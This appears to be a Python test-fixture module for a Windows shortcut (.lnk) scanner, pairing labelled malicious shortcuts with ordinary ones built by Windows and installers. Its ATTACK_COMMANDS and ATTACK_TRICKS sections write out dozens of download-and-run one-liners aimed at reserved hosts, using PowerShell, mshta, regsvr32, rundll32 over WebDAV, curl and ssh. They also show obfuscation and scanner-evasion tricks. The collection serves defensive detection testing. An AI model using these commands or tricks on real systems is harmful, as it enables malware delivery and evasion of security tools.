"""Shortcuts for tests/test_shortcuts.py: ways in which attacks have used them, and what Windows,
installers and administrators put into theirs. Inert: the servers are reserved names and numbers
(203.0.113.0/24, example.*, .invalid) and nothing is ever started."""

import re
import struct

from tests import lnk_builder as lnk
from tests.lnk_builder import made_by_windows, shortcut

SYS = "C:\\Windows\\System32\\"
CMD = SYS + "cmd.exe"
PS = SYS + "WindowsPowerShell\\v1.0\\powershell.exe"
WINWORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
ACROBAT = "C:\\Program Files\\Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe"
OFFICE_ICON = "C:\\Windows\\Installer\\{90160000-0011-0000-1000-0000000FF1CE}\\wordicon.exe"
BESIDE = "/c .\\data\\a.bat"                       # what most tricks below start


def line(text):
    """A shortcut that Windows makes for a command line."""
    if text.startswith('"'):
        program, _, rest = text[1:].partition('"')
    else:
        program = re.match(r"%comspec%|.*?\.(?:exe|bat|cmd)(?=\s|\Z)", text, re.I).group()
        rest = text[len(program):]
    return made_by_windows(program, rest.strip(" "))


ATTACK_COMMANDS = {
    "download and run": PS + ' -w hidden -c "iwr http://203.0.113.9/a|iex"',
    "page of a server": CMD + " /c start /min mshta http://203.0.113.9/a.hta",
    "page of a named server": SYS + "mshta.exe https://files.example.net/doc/view",
    "script in the address": SYS + "mshta.exe javascript:a=GetObject(\"script:https://files.example.net/a.sct\").Exec();close();",
    "started by forfiles": SYS + 'forfiles.exe /p C:\\Windows /m notepad.exe /c "powershell . mshta http://203.0.113.9/a"',
    "curl and a script": CMD + " /c curl -o %TEMP%\\a.js http://203.0.113.9/a.js & wscript %TEMP%\\a.js",
    "curl and a program": CMD + " /c curl -s -L -o %TEMP%\\a.exe https://files.example.net/a.exe & start %TEMP%\\a.exe",
    "library on a web server": SYS + "rundll32.exe \\\\203.0.113.9@80\\share\\a.dll,Start",
    "library on a named web server": SYS + "rundll32.exe \\\\files.example.net@SSL\\DavWWWRoot\\a.dll,Start",
    "library beside it": SYS + "rundll32.exe documents.dll,DllRegisterServer",
    "library without its ending": SYS + "rundll32.exe data\\readme.txt,Start",
    "library in the shared folder": SYS + "rundll32.exe C:\\Users\\Public\\a.dll,Start",
    "ssh runs a command": SYS + 'OpenSSH\\ssh.exe -o ProxyCommand="powershell iwr http://203.0.113.9/a|iex" .',
    "ssh runs one afterwards": SYS + 'OpenSSH\\ssh.exe -o "PermitLocalCommand=yes" -o "LocalCommand=scp root@203.0.113.9:/home/a.exe '
                               'C:\\Users\\Public\\. && C:\\Users\\Public\\a.exe" root@203.0.113.9',
    "script in the shortcut": CMD + " /c findstr /b xyz Invoice9.lnk > %TEMP%\\a.js & cscript %TEMP%\\a.js",
    "archive in the shortcut": PS + " -w hidden -c \"$l=gci *.lnk|?{$_.length -eq 0x1A2B3C};$b=[IO.File]::ReadAllBytes($l);"
                               "[IO.File]::WriteAllBytes('%TEMP%\\a.zip',$b[5000..90000]);Expand-Archive %TEMP%\\a.zip;start a.exe\"",
    "command in pieces": CMD + " /v /c set x=powers&& set y=hell&& call %x%%y% -w hidden -enc "
                               "aQBlAHgAIAAoAGkAdwByACAAaAB0AHQAcAA6AC8ALwAyADAAMwAuADAALgAxADEAMwAuADkALwBhACkA",
    "command out of a variable": CMD + " /c %ProgramData:~0,1%%ProgramData:~9,2% /c powershell -c \"iwr http://203.0.113.9/a|iex\"",
    "command with carets": CMD + " /c p^o^w^e^r^s^h^e^l^l -c \"iwr http://203.0.113.9/a|iex\"",
    "library copied and loaded": CMD + " /c xcopy /y /h .\\data\\a.dll %TEMP% & rundll32 %TEMP%\\a.dll,#1",
    "program copied and started": CMD + " /c copy /y data\\1.tmp C:\\ProgramData\\a.exe & C:\\ProgramData\\a.exe",
    "folder that nobody sees": CMD + " /c start _\\_\\_\\setup.exe",
    "document as a cover": CMD + " /c start data\\setup.exe & start .\\Invoice.pdf",
    "started by wmic": SYS + 'wbem\\WMIC.exe process call create "powershell iwr http://203.0.113.9/a|iex"',
    "window without a window": SYS + "conhost.exe --headless powershell iwr http://203.0.113.9/a|iex",
    "package of a server": SYS + "msiexec.exe /q /i http://203.0.113.9/a.msi",
    "package of a named server": SYS + "msiexec.exe /q /i https://files.example.net/a.msi",
    "scriptlet of a server": SYS + "regsvr32.exe /s /n /u /i:http://203.0.113.9/a.sct scrobj.dll",
    "folder on a web server": "C:\\Windows\\explorer.exe \\\\203.0.113.9@80\\DavWWWRoot\\docs",
    "search on a web server": "C:\\Windows\\explorer.exe \"search-ms:query=Invoice&crumb=location:"
                              "\\\\203.0.113.9@80\\DavWWWRoot&displayname=Downloads\"",
    "started for a server": SYS + "ScriptRunner.exe -appvscript \\\\203.0.113.9\\share\\a.exe",
}

# sign -> name -> the file. What the window shows is not what starts, or it brings its load along.
ATTACK_TRICKS = {
    "deceives": {
        "program in pieces": shortcut(CMD, "/v /c set x=powers&& set y=hell&& call %x%%y% -w hidden -enc aQBlAHgA"),
        "blanks": shortcut(CMD, " " * 400 + "/c start notepad & .\\data\\a.bat"),
        "line ends": shortcut(CMD, "\n\r\t" * 120 + BESIDE),
        "blanks after a word": shortcut(CMD, "/c" + " " * 300 + ".\\data\\a.bat"),
        "empty variable": shortcut(CMD, BESIDE, variable=""),
        "quotes in the variable": shortcut(CMD, BESIDE, variable='"C:\\Reports\\Invoice.pdf"'),
        "other program in the variable": shortcut(CMD, BESIDE, variable="%windir%\\system32\\notepad.exe"),
        "old half of the variable": shortcut("C:\\Reports\\Invoice.pdf", BESIDE, variable=("%windir%\\system32\\cmd.exe", "")),
        "document in the list": shortcut(CMD, BESIDE, listed="C:\\Reports\\Invoice.pdf"),
        "dot at the end": shortcut(info=CMD, arguments=BESIDE, listed=[
            lnk.root(), lnk.volume(), lnk.entry("Windows", True), lnk.entry("System32", True), lnk.entry("cmd.exe.")]),
        "path in one item": shortcut(info="", arguments=BESIDE,
                                     listed=[lnk.root(), lnk.volume(), lnk.entry("Windows\\System32\\cmd.exe")]),
        "name alone": shortcut(info="", arguments=BESIDE, listed=[lnk.entry("cmd.exe")]),
        "description of a document": shortcut(CMD, BESIDE, name="Type: PDF Document\nSize: 2.31 MB\nDate modified: 12/03/2026 09:14"),
        "icon of a reader": shortcut(CMD, BESIDE, icon=ACROBAT, show=7),
        "icon of a browser": shortcut(PS, "-ep bypass -f data\\a.ps1", icon="%ProgramFiles(x86)%\\Microsoft\\Edge\\Application\\msedge.exe"),
        "icon of Word": shortcut(CMD, "/c data\\a.cmd", icon=WINWORD, show=7),
    },
    "hidden_payload": {
        "archive behind it": shortcut(PS, "-w hidden -c \"$f=gci *.lnk|select -f 1;$b=gc $f -enc byte -raw\"",
                                      behind=b"PK\x03\x04" + bytes(range(1, 256)) * 300),
        "page behind it": shortcut(SYS + "mshta.exe", "%cd%\\Invoice.lnk", behind=b"<html><script>x</script></html>" * 60),
        "larger than scanners read": shortcut(CMD, BESIDE, behind=b"\0" * 3_000_000),
        "block of its own": shortcut(CMD, BESIDE, blocks=struct.pack("<II", 300_008, 0xA00000FF) + b"x" * 300_000),
    },
    "remote": {
        "program on a web server": shortcut("\\\\files.example.net@SSL\\DavWWWRoot\\Invoice.exe"),
        "folder on a web server": shortcut("\\\\203.0.113.9@8080\\docs"),
        "icon": shortcut("C:\\Reports\\a.txt", icon="\\\\203.0.113.9\\s\\a.ico"),
        "icon with variables": shortcut("C:\\Reports\\a.txt", icon_variable="\\\\203.0.113.9\\s\\a.ico"),
        "working folder": shortcut(SYS + "iediagcmd.exe", folder="\\\\203.0.113.9@ssl@443\\DavWWWRoot\\tools"),
        "address": shortcut(listed=[lnk.root(lnk.INTERNET), lnk.address("http://203.0.113.9/a.hta")], info=""),
    },
    "odd_place": {
        "item of the control panel": shortcut(info="", listed=[
            lnk.root(), b"\x2e\x00" + lnk.CONTROL_PANEL, lnk.control_panel_file("E:\\a.dll")]),
        "panel of a stranger": shortcut("C:\\Users\\anna\\Downloads\\a.cpl"),
        "folder of underscores": shortcut(relative="_\\_\\_\\setup.exe"),
        "folder of a blank": shortcut(CMD, "/c \"" + chr(0xA0) + "\\a.exe\""),
        "folder of the Mac": shortcut(CMD, "/c __MACOSX\\.a\\a.exe"),
        "recycle bin": shortcut(CMD, "/c start $RECYCLE.BIN\\S-1-5-21\\a.exe"),
        "script in the shared folder": shortcut("C:\\Users\\Public\\a.bat"),
        "screen saver in the shared folder": shortcut("C:\\Users\\Public\\a.scr"),
        "temporary folder by cmd": shortcut(CMD, "/c start %TEMP%\\a.exe"),
        "library by its number": shortcut(SYS + "rundll32.exe", "/s main.dll,#1", folder="%CD%"),
    },
}

# Ordinary in a shortcut that was made on this computer, and a trick in one from somebody else.
ODD_FROM_OUTSIDE = {
    "odd_place": {
        "temporary folder": shortcut("C:\\Users\\anna\\AppData\\Local\\Temp\\a.exe"),
        "temporary folder by its variable": shortcut(info="", variable="%TEMP%\\App\\App.exe"),
        "package and switches": shortcut("C:\\Windows\\Temp\\setup.msi", "/quiet /norestart"),
        "shared folder": shortcut("C:\\Users\\Public\\a.exe", relative="..\\..\\Public\\a.exe"),
        "given to a program": shortcut("C:\\Program Files\\App\\app.exe", "/run C:\\Windows\\Temp\\a.exe"),
    },
    "remote": {
        "program": shortcut("\\\\203.0.113.9\\share\\Invoice.exe"),
        "package": shortcut("\\\\203.0.113.9\\share\\Invoice.msi", "/quiet"),
        "program by the longer number": shortcut("\\\\2001-db8--9.ipv6-literal.net\\share\\Invoice.exe"),
        "program with its icon and folder": shortcut("\\\\203.0.113.9\\share\\a.exe", folder="\\\\203.0.113.9\\share",
                                                     icon="\\\\203.0.113.9\\share\\a.ico"),
    },
    "remote_folder": {
        "folder": shortcut("\\\\203.0.113.9\\documents"),
        "document": shortcut("\\\\203.0.113.9\\documents\\a.pdf"),
        "folder by explorer": shortcut("C:\\Windows\\explorer.exe", "\\\\203.0.113.9\\documents"),
        "folder as a drive": shortcut(CMD, "/c net use Z: \\\\203.0.113.9\\documents"),
    },
}

ORDINARY_COMMANDS = {
    "PowerShell": PS,
    "prompt of Visual Studio": '%comspec% /k "C:\\Program Files\\Microsoft Visual Studio\\2022\\Community\\Common7\\Tools\\VsDevCmd.bat"',
    "PowerShell of Visual Studio": PS + ' -noe -c "&{Import-Module """C:\\Program Files\\Microsoft Visual Studio\\2022\\Community'
                                   '\\Common7\\Tools\\Microsoft.VisualStudio.DevShell.dll"""; Enter-VsDevShell d6e4dc2c}"',
    "Anaconda": '%windir%\\System32\\cmd.exe "/K" C:\\ProgramData\\Anaconda3\\Scripts\\activate.bat C:\\ProgramData\\Anaconda3',
    "PowerShell of Anaconda": '%windir%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -ExecutionPolicy ByPass -NoExit -Command '
                              '"& \'C:\\ProgramData\\Anaconda3\\shell\\condabin\\conda-hook.ps1\' ; conda activate \'C:\\ProgramData\\Anaconda3\' "',
    "Exchange": PS + " -noexit -command \". 'C:\\Program Files\\Microsoft\\Exchange Server\\V15\\bin\\RemoteExchange.ps1'; "
                     "Connect-ExchangeServer -auto -ClientApplication:ManagementShell \"",
    "own script": PS + ' -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "C:\\Scripts\\toggle_theme.ps1"',
    "own script of wscript": SYS + 'wscript.exe //B //NoLogo "C:\\Scripts\\hidden.vbs"',
    "help page": SYS + 'mshta.exe "C:\\Program Files\\HP\\HP Printer\\help.hta"',
    "uninstall": SYS + "msiexec.exe /x {26A24AE4-039D-4CA4-87B4-2F32180381F0}",
    "old installer": SYS + "RunDll32.EXE C:\\PROGRA~1\\COMMON~1\\INSTAL~1\\PROFES~1\\RunTime\\10\\01\\Intel32\\Ctor.dll,LaunchSetup "
                           "\"C:\\Program Files\\InstallShield Installation Information\\{ABC}\\Setup.exe\" -l0x9 -removeonly",
    "time and date": SYS + "rundll32.exe shell32.dll,Control_RunDLL timedate.cpl",
    "lock": SYS + "rundll32.exe user32.dll,LockWorkStation",
    "page of the maker": SYS + "rundll32.exe url.dll,FileProtocolHandler https://support.example.com",
    "variables": SYS + "rundll32.exe sysdm.cpl,EditEnvironmentVariables",
    "remove a library": SYS + 'regsvr32.exe /u "C:\\Program Files\\App\\ext.dll"',
    "app of the store": "C:\\Windows\\explorer.exe shell:AppsFolder\\Microsoft.WindowsCalculator_8wekyb3d8bbwe!App",
    "web app": '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --app=https://mail.example.com/',
    "drive of the company": CMD + " /c net use Z: \\\\fileserver\\share /persistent:no & explorer Z:\\",
    "program of the company": "\\\\files.corp.example.com\\apps\\tool.exe",
    "program of the home server": "\\\\192.168.1.10\\public\\tool.exe",
    "copied from the company": CMD + " /c copy /y \\\\fileserver\\apps\\front.accde %APPDATA%\\front.accde & start %APPDATA%\\front.accde",
    "events": CMD + " /c wevtutil qe System /c:50 /f:text > %TEMP%\\events.txt & notepad %TEMP%\\events.txt",
    "server room": SYS + 'OpenSSH\\ssh.exe -o ProxyCommand="ssh -W %h:%p jump.example.com" admin@10.0.0.5',
    "updater": "C:\\Users\\anna\\AppData\\Local\\Discord\\Update.exe --processStart Discord.exe",
    "backup": CMD + " /c robocopy C:\\Work D:\\Backup /mir /r:1",
}

ORDINARY_SHORTCUTS = {
    "report.pdf.lnk": shortcut("C:\\Users\\anna\\Documents\\report.pdf", relative="..\\Documents\\report.pdf"),
    "budget.xlsx.lnk": shortcut("\\\\fileserver\\finance\\budget.xlsx"),
    "manual.pdf.lnk": shortcut(ACROBAT, "\"C:\\Docs\\manual.pdf\""),
    "Portable.lnk": shortcut(CMD, "/c start \"\" \"App\\Launcher.exe\"", show=7),
    "Portable 2.lnk": shortcut("C:\\Windows\\explorer.exe", "\"App\\Program.exe\""),
    "System.lnk": shortcut(SYS + "sysdm.cpl", relative="..\\..\\..\\..\\Windows\\System32\\sysdm.cpl"),
    "Projects.lnk": shortcut("C:\\Work\\Projects"),
    "D.lnk": shortcut("D:\\", info="D:\\"),
    "Calendar.lnk": shortcut(info="", listed=[
        lnk.root(lnk.APPLICATIONS), b"\0\0" + struct.pack("<H", 8) + b"APPS1SPS" + b"\0" * 60]),
    "Mouse.lnk": shortcut(info="", listed=[
        lnk.root(), b"\x2e\x00" + lnk.CONTROL_PANEL, lnk.control_panel_file("C:\\Windows\\system32\\main.cpl")]),
    "Bookmark.lnk": shortcut(listed=[lnk.root(lnk.INTERNET), lnk.address("https://www.example.com/")], info=""),
    "Word.lnk": shortcut(OFFICE_ICON, icon=OFFICE_ICON, flags=lnk.INSTALLER,
                         blocks=lnk.path_block("w_1^VX!!!!!!!!!MKKSkWORDFiles>tW{~$4Q]c@II=l2xaTO5", signature=6)),
    "Two programs.lnk": shortcut(CMD, "/c start \"\" \"C:\\Program Files\\A\\a.exe\" & start \"\" \"C:\\Users\\anna\\Desktop\\B.lnk\""),
    "Sales.lnk": shortcut(CMD, "/c start excel C:\\Reports\\sales.xlsx", icon="C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE"),
    "Storage.lnk": shortcut("\\\\nas.example.com@5005\\DavWWWRoot\\home"),
    "Icon of the company.lnk": shortcut("C:\\Program Files\\App\\app.exe", icon="\\\\fileserver\\icons\\app.ico"),
    "Tool.lnk": shortcut("C:\\Users\\anna\\Tools\\tidy.vbs", relative=".\\tidy.vbs"),
    "Description.lnk": shortcut("C:\\Program Files\\App\\app.exe", name="Shows the size and the type of your files"),
    "Old.lnk": shortcut("C:\\Program Files\\App\\app.exe", "/start", wide=False, name="Old program"),
    "Accents.lnk": shortcut("C:\\Programme\\B\u00fcro\\B\u00fcro.exe"),
    "Short names.lnk": shortcut("C:\\Program Files\\App\\application.exe", info="C:\\PROGRA~1\\App\\APPLIC~1.EXE"),
}
